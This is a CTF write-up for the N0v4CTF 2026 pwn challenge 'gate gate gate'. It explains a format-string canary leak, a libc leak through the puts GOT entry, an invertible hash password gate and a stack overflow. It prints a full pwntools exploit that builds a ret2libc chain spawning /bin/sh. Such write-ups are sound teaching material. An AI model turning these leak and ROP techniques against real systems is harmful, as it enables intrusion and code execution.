---
title: gate gate gate
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Three gates: a format-string leak of the canary and PIE base, a puts GOT leak for libc, and a password check built from a byte-wise hash recipe keyed on those leaks. Beating gate 3 opens a stack overflow for ret2libc.
summary: N0v4CTF 2026 · format string leak, hash gate, ret2libc
solver: w6rst
points: 500
files:
  - chall
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Full
  canary: true
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

`main` primes two globals and then calls the three gates in order:

<div class="code">
<pre><code>g_canary    = fs:0x28     -&gt; 0x4058
g_libc_leak = GOT[puts]   -&gt; 0x4060
gate1(); gate2(); gate3();</code></pre>
</div>

**Gate 1** reads 0x3f bytes into `rbp-0x50` and calls `printf(name)`. Two leaks are reachable:

<div class="code">
<pre><code>arg 15 -&gt; stack canary (ends in 0x00)
arg 17 -&gt; return address into main = PIE base + 0x1ab4 (main = 0x1a30)</code></pre>
</div>

**Gate 2** prints the `puts` GOT entry with `printf("Debug leak: %p", ...)`. With Full RELRO the entry is resolved at load time, so it is the real `puts` address.

**Gate 3** allows four attempts. Each attempt reads 0x3f bytes, strips the newline with `strcspn`, and calls `gate3_check`. On success it prints `Success!` and calls `vulnerable_function`; on failure it counts the attempt and sleeps.

## Vulnerability

There are two independent weaknesses.

*Gate 3's check is invertible.* `gate3_check` requires `strlen == 7`, derives a one-byte key, then:

<div class="code">
<pre><code>key      = derive_key_byte()
expected[i] = obfuscated_hash[i] ^ key
memcmp(hash_forward(input), expected, 7)</code></pre>
</div>

`derive_key_byte()` XORs the low two bytes of `g_canary` and the low two bytes of `g_libc_leak`:

<div class="code">
<pre><code>key = (canary &amp; 0xff) ^ (canary &gt;&gt; 8 &amp; 0xff)
    ^ (puts &amp; 0xff)   ^ (puts &gt;&gt; 8 &amp; 0xff)</code></pre>
</div>

`obfuscated_hash` is a copy of the 7-byte `pure_hash` at `0x20d1`:

<div class="code">
<pre><code>31 a0 15 9d ae 32 2d</code></pre>
</div>

`hash_forward` applies eight recipe steps **per byte, independently** (recipe at `0x4010`):

<div class="code">
<pre><code>(0,0x5a) (2,0x03) (1,0x11) (0,0x7f)
(3,0x05) (1,0x22) (2,0x01) (4,0xfb)
  xor      rol3     add11     xor7f
  ror5     add22    rol1      mod 0xfb</code></pre>
</div>

Because the steps are per-byte, each password byte can be brute-forced independently (256 tries). `mod 0xfb` is not injective, so the solver simply picks the printable candidate.

*Gate 3's success path overflows.* `vulnerable_function` does `read(0, rbp-0x50, 0x100)`, so the canary at `rbp-8` is at offset `0x48` and the return address at `0x58`.

One deployment detail matters: the shipped `libc.so.6` (`puts = 0x80e50`) is **not** the remote one. The live leak ends in `0xda0`, so `puts` offset is `0x87da0`; with base forced to a page boundary that is `0x...7000`. Fingerprinting `puts=da0` plus `__libc_start_main_ret=d90` on libc.rip identified `libc6_2.35-0ubuntu3.18_amd64` (`puts 0x80da0`, `system 0x50d00`), and `puts - 0x80da0` landed exactly on a page boundary, confirming it.

## Exploitation

1. Leak `%15$p` (canary) and stop at the first `Success`.
2. Parse the `Debug leak:` line for `puts`; compute `libc.address`.
3. Recompute `key` from the two low-byte pairs, invert the recipe with the brute force, and send the 7-byte password.
4. On `Success!`, send the ret2libc chain:

<div class="code">
<pre><code>padding(0x48) | canary | saved rbp | ret | pop rdi; ret
| "/bin/sh" | system</code></pre>
</div>

The bare `ret` handles 16-byte alignment for `system`. PIE is never needed: the chain uses libc gadgets only, which the `puts` leak already locates.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./x/chall'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
libc = ELF(<span class="s">'./libc_remote.so'</span>, checksec=<span class="k">False</span>)   <span class="c"># libc6_2.35-0ubuntu3.18_amd64</span>
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>   <span class="c"># 'debug' for packet tracing</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
OBF = [<span class="n">0x31</span>, <span class="n">0xA0</span>, <span class="n">0x15</span>, <span class="n">0x9D</span>, <span class="n">0xAE</span>, <span class="n">0x32</span>, <span class="n">0x2D</span>]
<!-- -->
rol8 = <span class="k">lambda</span> x, n: ((x &lt;&lt; n) | (x &gt;&gt; (<span class="n">8</span> - n))) &amp; <span class="n">0xFF</span>
ror8 = <span class="k">lambda</span> x, n: ((x &gt;&gt; n) | (x &lt;&lt; (<span class="n">8</span> - n))) &amp; <span class="n">0xFF</span>
<!-- -->
<span class="k">def</span> H(x):
    x ^= <span class="n">0x5A</span>
    x = rol8(x, <span class="n">3</span>)
    x = (x + <span class="n">0x11</span>) &amp; <span class="n">0xFF</span>
    x ^= <span class="n">0x7F</span>
    x = ror8(x, <span class="n">5</span>)
    x = (x + <span class="n">0x22</span>) &amp; <span class="n">0xFF</span>
    <span class="k">return</span> rol8(x, <span class="n">1</span>) % <span class="n">0xFB</span>
<!-- -->
<span class="k">def</span> solve_password(key):
    pw = b<span class="s">""</span>
    <span class="k">for</span> t <span class="k">in</span> OBF:
        cands = [b <span class="k">for</span> b <span class="k">in</span> range(<span class="n">1</span>, <span class="n">256</span>) <span class="k">if</span> b != <span class="n">0x0A</span> <span class="k">and</span> H(b) == (t ^ key)]
        cands.sort(key=<span class="k">lambda</span> b: (<span class="k">not</span> (<span class="n">32</span> &lt;= b &lt; <span class="n">127</span>), b))
        pw += bytes([cands[<span class="n">0</span>]])
    <span class="k">return</span> pw
<!-- -->
io = start()
<!-- -->
sa(b<span class="s">'&gt; '</span>, b<span class="s">'%15$p'</span>)
canary = int(io.recvuntil(b<span class="s">'Success'</span>).split(b<span class="s">'Success'</span>)[<span class="n">0</span>].strip(), <span class="n">16</span>)
<!-- -->
io.recvuntil(b<span class="s">'Debug leak: '</span>)
puts_addr = int(io.recvline().strip(), <span class="n">16</span>)
io.recvuntil(b<span class="s">'Success'</span>)
libc.address = puts_addr - libc.sym[<span class="s">'puts'</span>]
logleak(<span class="s">'canary'</span>, canary)
logleak(<span class="s">'puts'</span>, puts_addr)
loglibc()
rop = ROP(libc)
<!-- -->
key = ((canary &amp; <span class="n">0xFF</span>) ^ ((canary &gt;&gt; <span class="n">8</span>) &amp; <span class="n">0xFF</span>)) ^ ((puts_addr &amp; <span class="n">0xFF</span>) ^ ((puts_addr &gt;&gt; <span class="n">8</span>) &amp; <span class="n">0xFF</span>))
sa(b<span class="s">'&gt; '</span>, solve_password(key))
io.recvuntil(b<span class="s">'Success!'</span>)
<!-- -->
payload = flat(
    b<span class="s">'A'</span> * <span class="n">0x48</span>,
    p64(canary),
    p64(<span class="n">0x0</span>),
    rop.find_gadget([<span class="s">'ret'</span>]).address,
    rop.find_gadget([<span class="s">'pop rdi'</span>, <span class="s">'ret'</span>]).address,
    next(libc.search(b<span class="s">'/bin/sh'</span>)),
    libc.sym[<span class="s">'system'</span>],
)
<!-- -->
sa(b<span class="s">'&gt; '</span>, payload)
<!-- -->
<span class="c">#sl(b'cat flag.txt')</span>
<!-- -->
io.interactive()</code></pre>
</div>
